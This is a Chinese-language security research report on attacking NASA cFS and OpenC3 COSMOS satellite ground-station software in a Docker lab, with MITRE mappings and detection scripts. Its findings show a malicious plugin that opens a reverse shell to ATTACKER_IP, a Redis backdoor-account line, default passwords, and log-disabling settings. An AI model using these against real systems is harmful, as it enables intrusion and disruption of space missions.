# 衛星資安攻防研究：cFS 與 OpenC3 地面站滲透測試

## Overview

- **研究問題**：開源衛星地面站與飛行系統（NASA cFS + OpenC3 COSMOS）在預設配置下是否存在可被利用的安全弱點？攻擊者能否在無身分驗證的情況下注入指令、劫持遙測、植入後門？
- **動機**：衛星系統長期被視為封閉、難以存取的環境，資安研究相對稀少。隨著開源太空軟體（cFS、COSMOS、OpenC3）的普及，其安全性亟需被系統性地驗證。若地面站或飛行軟體存在設計層級的安全缺陷，攻擊者可透過網路造成任務癱瘓、遙測竊取乃至衛星失控。
- **核心發現 / 結論**：
  1. cFS CI_LAB 在預設配置下完全不驗證 CCSDS 指令封包來源，任意攻擊者可注入指令（POC-03）
  2. OpenC3 Redis 憑證以明文儲存於 `.env`，且已知預設密碼可直接登入 dump 所有帳號（POC-05）
  3. Plugin 系統不驗證 gem 簽章，可植入惡意微服務取得 operator 容器 RCE（POC-08）
  4. 遙測可被單一未認證指令劫持至攻擊者 IP，造成任務盲目（POC-19）
  5. SCH_LAB 排程表僅驗證 magic number，無 HMAC，可被替換導致所有任務 HK 中斷（POC-21）
  6. cFS 建構系統缺少所有標準二進位加固旗標（POC-23）
- **適用範圍**：NASA cFS v7.0.0+dev0（Draco）、OpenC3 COSMOS 6.10.4，於 Docker Compose 環境中以預設配置部署的場景

---

## Background

NASA 的 Core Flight System（cFS）是一套廣泛使用的開源航太飛行軟體框架，提供模組化的 App 架構，可用於衛星、火箭及各類太空任務。OpenC3 COSMOS 則是對應的開源地面站軟體，透過 UDP 與 cFS 進行遙測（TM）和遙控（TC）的交換，並以 Redis 為核心資料庫儲存系統狀態與插件設定。

實驗環境：
- **飛行端**：cFS 執行於 Docker container，暴露 UDP 1234（CI_LAB 指令接收）、UDP 1235（TO_LAB 遙測輸出）
- **地面站端**：OpenC3 COSMOS（含 Redis、MinIO、Traefik、operator container）以 Docker Compose 部署，Web UI 綁定於 `http://127.0.0.1:2900`
- **輔助工具**：COSMOS（HSFL cosmos-docker）用於衛星 agent 模擬

### Related Work

- MITRE ATT&CK for ICS：本研究技術與 ICS/SCADA 攻擊技術（T1040、T1485、T1565 等）高度重疊，首次系統性對映至衛星域
- cFS 官方文件並無針對 CI_LAB 的安全警告，CCSDS 標準本身並不強制要求 HMAC（SDLS 為選用）
- 既有 CTF 太空賽（SpaceCTF、HackASat）驗證了類似弱點的存在，但本研究提供完整的 APT Kill Chain 與鑑識對映

---

## Problem Statement

- **輸入**：已知開源衛星地面站（OpenC3 COSMOS 6.10.4）與飛行軟體（NASA cFS v7.x）的預設配置部署環境
- **輸出 / 目標**：系統性找出可被利用的安全弱點，建立完整的攻擊 PoC（含指令注入、憑證收割、後門植入、反鑑識、遙測劫持），並提供對應的威脅狩獵與鑑識查詢方法
- **限制 / 假設**：
  - 攻擊者位於同一 Docker 內網（初始存取已完成），或能直接到達 cFS UDP 端口
  - 所有 PoC 設計為隔離測試環境使用，均含自動清理機制
  - 不涉及真實在軌衛星；測試於本機 Docker Compose 環境執行

---

## Methodology

### 流程概覽

```
[環境架設] --> [Port Scanning / 初步偵察] --> [憑證收割]
    --> [後門植入（Redis ACL / Plugin）] --> [cFS 指令注入]
    --> [遙測劫持 / 排程破壞] --> [反鑑識] --> [威脅狩獵驗證]
```

### Step 1：環境架設（COSMOS / cFS / OpenC3）

分別部署三套衛星相關軟體，建立完整的 TM/TC 通訊鏈路：

1. **COSMOS（HSFL）**：git clone `hsfl/cosmos-docker`，修正 `docker-compose.yml` 中 `max-file`/`max-size` 缺引號問題後以 `sudo docker-compose up` 啟動；執行 `agent_001` 建立衛星 heartbeat
2. **NASA cFS**：clone repo 並初始化 submodule，建立 Dockerfile 以 Ubuntu 25.04 為基底編譯，docker run 時暴露 UDP 1234/1235
3. **OpenC3 COSMOS**：`./openc3.sh start` 啟動（Debian/Kali @ WSL2），產生 CFS plugin scaffold，設定 `plugin.txt` 綁定 UDP 介面，上傳 `.gem` 完成 TM/TC 資料交換

### Step 2：初步偵察

- Port scan 定位 Redis（`172.18.0.3:6379`）
- 解析 `.env` 識別所有明文憑證變數（`OPENC3_REDIS_PASSWORD`、`OPENC3_SERVICE_PASSWORD` 等）
- 讀取 `openc3-redis/users.acl`，分析 SHA-256 雜湊與帳號權限

### Step 3：漏洞利用（PoC 執行）

依攻擊鏈順序執行各 PoC（詳見 Results & Findings）：

```
POC-05（憑證收割）→ POC-02（Redis 後門）→ POC-03（cFS 指令注入）
→ POC-08（惡意 Plugin）→ POC-01（反鑑識）
→ POC-18~24（cFS 精準攻擊語義層）
```

### Step 4：威脅狩獵驗證

針對每個 PoC 執行對應的 hunt 腳本，確認 IoC 可偵測性：

- `hunt_poc01_redis_config.py`：偵測 Redis 設定竄改
- `quick_forensics.sh`：一鍵彙整所有攻擊後鑑識指標
- 對照 EVS 日誌、Redis MONITOR、Traefik 存取 log

---

## Tools & Techniques

### cFS（NASA Core Flight System）

- **用途**：衛星飛行軟體框架，模擬衛星端指令接收（CI_LAB）與遙測輸出（TO_LAB）
- **版本 / 來源**：v7.0.0+dev0 (Draco)，`https://github.com/nasa/cFS`

#### **安裝**

```bash
git clone https://github.com/nasa/cFS.git
cd cFS
git submodule init && git submodule update
cp cfe/cmake/Makefile.sample Makefile
cp -r cfe/cmake/sample_defs sample_defs
# 使用 Dockerfile 建立容器映像
docker build -t cfs .
docker run --cap-add CAP_SYS_RESOURCE --net=cosmos-project_default \
    --name cfs -p1234:1234/udp -p1235:1235 cfs
```

#### **注意事項 / 已知限制**：

- CI_LAB 預設接受任何來源的 CCSDS UDP 封包，無來源驗證
- TO_LAB 遙測目的地可由外部指令動態修改，無白名單機制

---

### OpenC3 COSMOS

- **用途**：地面站軟體，接收/發送 TM/TC，以 Redis 儲存系統狀態，以 Plugin 系統擴充功能
- **版本 / 來源**：6.10.4，`https://openc3.com`

#### **安裝**

```bash
./openc3.sh start
# 瀏覽器開啟 http://localhost:2900
./openc3.sh cli generate plugin CFS
cd openc3-cosmos-cfs
../openc3.sh cli rake build VERSION=1.0.0
```

#### **注意事項 / 已知限制**：

- Ubuntu 22.04 存在 Docker 相容性問題，建議使用 Debian/Kali
- Plugin 系統不驗證 `.gem` 簽章，任何具備管理 API 權限者均可植入後門微服務

---

### Redis CLI

- **用途**：直接操作 OpenC3 後端資料庫，用於憑證收割、後門帳號植入、反鑑識操作
- **版本 / 來源**：OpenC3 內建 `openc3-redis:6.10.4` Docker image

#### **使用方式**

```bash
docker exec -it cosmos-project-openc3-redis-1 redis-cli
AUTH admin adminpassword
ACL LIST    # 列出所有帳號
KEYS *      # 列出所有 key
CONFIG GET loglevel
```

---

### PoC 腳本集（Python）

- **用途**：自動化執行各攻擊向量，含結果驗證與自動清理
- **版本 / 來源**：自行開發，存放於 `apt_research/poc/`

#### **使用方式**

```bash
# 三階段攻擊鏈
python3 poc_chain_02_03_05.py \
  --redis-host 127.0.0.1 --cfs-host 127.0.0.1 \
  --admin-user admin --admin-pass adminpassword

# 個別 PoC 範例
python3 poc_03_cfs_command_injection.py
python3 poc_19_tolab_telemetry_hijack.py --cfs-host 127.0.0.1 --attacker-ip 127.0.0.1
python3 poc_23_build_hardening_audit.py --cfs-root ../../cFS --container cfs
```

#### **注意事項 / 已知限制**：

- 所有腳本僅供隔離測試環境使用
- `poc_08`、`poc_24` 等 install 模式執行後會自動卸載
- PoC 結果以 JSON 格式寫入 `poc_results/` 目錄

---

## Results & Findings

### Finding 1：憑證明文儲存與收割（T1552.001）

OpenC3 以 `.env` 明文儲存所有 Redis、MinIO、服務密碼；`users.acl` 雖以 SHA-256 儲存，但鹽值為空（直接 hash 原始密碼），可離線破解：

```bash
# .env 中的關鍵憑證變數
OPENC3_REDIS_USERNAME=openc3
OPENC3_REDIS_PASSWORD=openc3password
OPENC3_SERVICE_PASSWORD=openc3service
OPENC3_BUCKET_PASSWORD=openc3miniopassword

# SHA-256 驗證（以 scriptrunner 帳號為例）
echo -n 'scriptrunnerpassword' | openssl dgst -sha256
# SHA2-256(stdin)= e808c74e210256ee7cf3ec165271544167de776d526f7fa94243e5cdcc08b0c1
```

使用任一已知帳密登入 Redis 後，可透過 `ACL LIST` 取出所有帳號的雜湊，完成完整憑證收割（Credential Harvesting）。

**MITRE ATT&CK**：T1552.001（Credentials in Files）

---

### Finding 2：Redis ACL 後門植入（T1136, T1098）

攻擊者取得具 `+@admin` 權限帳號後，可新增具全域存取權的後門帳號，並透過 `ACL SAVE` 持久化至 `users.acl`：

```
user hacker on sanitize-payload #<sha256hash> ~* resetchannels +@all
```

**清除方式**：`ACL DELUSER svc_monitor`，並驗證 `ACL LIST` 輸出

**MITRE ATT&CK**：T1136（Create Account）、T1098（Account Manipulation）

---

### Finding 3：cFS 未認證指令注入（POC-03）

CI_LAB 在 UDP 1234 接受任何來源的合法格式 CCSDS 封包，無 HMAC、無 Nonce、無來源過濾：

```
[2026-04-07 21:17:44.556] [SUCCESS] CI_LAB NOOP sent to localhost:1234
[PROOF] 11 unauthenticated CCSDS packets injected
[PROOF] Includes telemetry redirect to attacker IP
```

cFS EVS 日誌確認指令被接受：
```
EVS Port1 ... 66/1/TO_LAB 3: TO telemetry output enabled for IP 10.0.0.99
EVS Port1 1971-131-13:24:00.64109 66/1/CFE_TIME 13: Set MET -- secs = 4022250974
```

時間竄改使 cFS 日誌時間戳從 `2098` 瞬間跳回 `1971`，直接破壞任務關鍵系統狀態。

**MITRE ATT&CK**：T1498、T1565.001

---

### Finding 4：惡意 Plugin 植入（POC-08）

OpenC3 plugin 系統接受未簽章的 `.gem` 格式插件。惡意 `plugin.txt` 可定義在 operator 容器內執行任意指令的 MICROSERVICE：

```
# 惡意 plugin.txt
MICROSERVICE EVIL_MS EVIL_MS
  WORK_DIR /tmp
  CMD bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```

`.gem` 建構所需 metadata 格式：
```yaml
--- !ruby/object:Gem::Specification
name: openc3-evil
version: !ruby/object:Gem::Version
  version: '1.0.0'
```

支援四種植入模式：`build`（僅建構）、`api`（HTTP API 上傳）、`fs`（直接寫 volume）、`both`（雙重植入）

**MITRE ATT&CK**：T1195.002、T1059.004

---

### Finding 5：Redis 反鑑識操作（POC-01）

攻擊者可透過 `CONFIG SET` 系統性銷毀稽核軌跡：

```
[HIGH]    loglevel = 'warning'       → 反鑑識：隱藏攻擊活動 (T1562.001)
[CRITICAL] save = ''                 → RDB save 停用：崩潰後資料全失 (T1485)
[HIGH]    slowlog-max-len = '0'      → 審計軌跡銷毀 (T1562.001)
[HIGH]    slowlog-log-slower-than = '-1' → 無法追蹤異常查詢 (T1562.001)
[HIGH]    maxmemory-policy = 'allkeys-random' → 隨機刪除遙測資料 (T1565.001)
[MEDIUM]  timeout = '0'             → 攻擊者連線永不超時斷線 (T1098)
```

威脅狩獵腳本 `hunt_poc01_redis_config.py` 可偵測全部 6 項異常，發現 CRITICAL 1 件、HIGH 4 件、MEDIUM 1 件。

---

### Finding 6：cFS 精準攻擊語義層（POC-18~24）

在 POC-03「開門證明」基礎上，POC-18~24 針對具體弱點展示特定任務影響：

| PoC | 弱點 | 核心攻擊手法 | 任務影響 |
|-----|------|------------|---------|
| POC-18 | CS-01：無重放防護 | 相同 SeqCount 封包重放 5 次全被接受 | 指令重放無限制 |
| POC-19 | CS-02：TO_LAB 無白名單 | `ENABLE_OUTPUT(dest_IP=attacker)` | 任務盲目（Mission Blackout）|
| POC-20 | CS-03：DataLength 未驗證 | DataLength=7 但送 12 bytes，trailing bytes 進 SB buffer | SB 堆積投毒 + DoS |
| POC-21 | CS-04：CFE_TBL 無 HMAC | `docker cp` 替換 `sch_lab_table.tbl`，所有 Period=0 | HK 全停、排程癱瘓 |
| POC-22 | CS-05：端口公式可預測 | `port = 1234 + CPU_id - 1` 枚舉所有 CPU | 廣播指令至全艦隊 |
| POC-23 | CS-06：建構未加固 | 靜態分析 CMakeLists，確認缺少所有加固旗標 | 堆疊溢位可直接蓋 return address |
| POC-24 | CS-07：Plugin 無簽章 | 安裝 `redis_tcp_proxy` plugin，暴露 TCP port 2950 | Redis 完全暴露，無需密碼 |

---

### Finding 7：APT Kill Chain 整合（POC-chain-02-03-05）

三階段完整攻擊鏈：

```
Phase 1 [POC-05] 憑證收割
  └─→ .env 解析 + Redis ACL LIST + 敏感 key 搜尋

Phase 2 [POC-02] Redis ACL 後門植入
  └─→ 建立 svc_monitor 全權帳號 + ACL SAVE 持久化

Phase 3 [POC-03] cFS 未認證指令注入
  └─→ CI_LAB NOOP + TO_LAB 遙測重定向 + TIME 竄改
```

MITRE ATT&CK 覆蓋範圍：

```
TA0001 初始存取   ← .env 憑證取得（T1552.001）
TA0003 持久性     ← Redis ACL 後門（T1136, T1098）
TA0005 防禦規避   ← CONFIG SET 降低日誌等級（T1562.001）
TA0009 蒐集       ← 遙測擷取（T1040, T1530）
TA0010 外洩       ← S3 匯出（T1530）
TA0040 影響       ← cFS 時間竄改、遙測偽造、任務盲目（T1485, T1565）
```

---

## Discussion

### 根本設計缺陷

cFS CI_LAB 設計時明確定義為「Lab」版本，即實驗用元件，原本不應部署於生產任務。然而開源社群與教育場景中大量使用預設配置，使其實際暴露面遠大於設計預期。CCSDS 標準雖提供 SDLS（Space Data Link Security）作為選用安全層，但 cFS 預設未啟用。

### OpenC3 的系統性問題

OpenC3 的安全問題來自多個層次的設計決策：
- 明文憑證管理（`.env`）便於部署但犧牲安全性
- Plugin 系統優先考慮擴展性，未要求程式碼簽章
- Redis 作為核心資料庫對內網完全信任，一旦內網被攻陷即全面淪陷

### 偵測可行性

所有 PoC 均留有可偵測的 IoC，且多數可透過現有 Redis MONITOR、EVS 日誌、Traefik 存取日誌即時識別。問題在於預設配置下這些 log 均未被集中分析，且攻擊者可優先執行反鑑識（降低 loglevel）壓縮偵測視窗。

### 侷限性

- 測試基於本機 Docker 環境，真實衛星系統可能存在額外的網路層隔離
- POC-23 為純靜態分析，未實際利用缺少加固旗標的二進位執行攻擊
- cFS 多 CPU 列舉（POC-22）在單 CPU 測試環境中僅能驗證公式邏輯，未完整驗證多節點場景

---

## Future Work

- [ ] 實作 CCSDS SDLS（Space Data Link Security）整合測試，驗證 HMAC 能否有效防禦 POC-03/18/19/20
- [ ] 針對 POC-23 發現的缺少加固旗標，開發實際可利用的堆疊溢位 PoC（需確認可執行的 overflow 向量）
- [ ] 擴展 POC-22 至真實多 CPU 部署場景（如 cFS-SpacecraftSimulator 多節點設定）
- [ ] 開發 OpenC3 Plugin 簽章驗證方案，作為 POC-08/24 的防禦對策
- [ ] 研究 Redis 替代方案（如 Vault）在地面站敏感憑證管理中的適用性
- [ ] 建立完整的 SIEM 規則集，對映本研究所有 IoC 至 Sigma 格式
- [ ] 擴展測試至其他衛星地面站軟體（如 YAMCS、Yamcs Studio）
- [ ] 研究供應鏈攻擊向量：惡意 OpenC3 Plugin 發布至公開 gem 伺服器

---

## References

- NASA cFS 官方文件：https://github.com/nasa/cFS
- OpenC3 COSMOS 官方文件：https://docs.openc3.com/docs/guides/cfs
- HSFL COSMOS：https://github.com/hsfl/cosmos
- MITRE ATT&CK for ICS：https://attack.mitre.org/matrices/ics/
- Redis ACL 安全文件：https://redis.io/docs/latest/operate/oss_and_stack/management/security/acl/
- Redis loglevel 設定參考：https://oneuptime.com/blog/post/2026-03-31-redis-logging-logfile-loglevel-syslog/view
- CCSDS 藍皮書（Space Data Link Security）：https://public.ccsds.org/
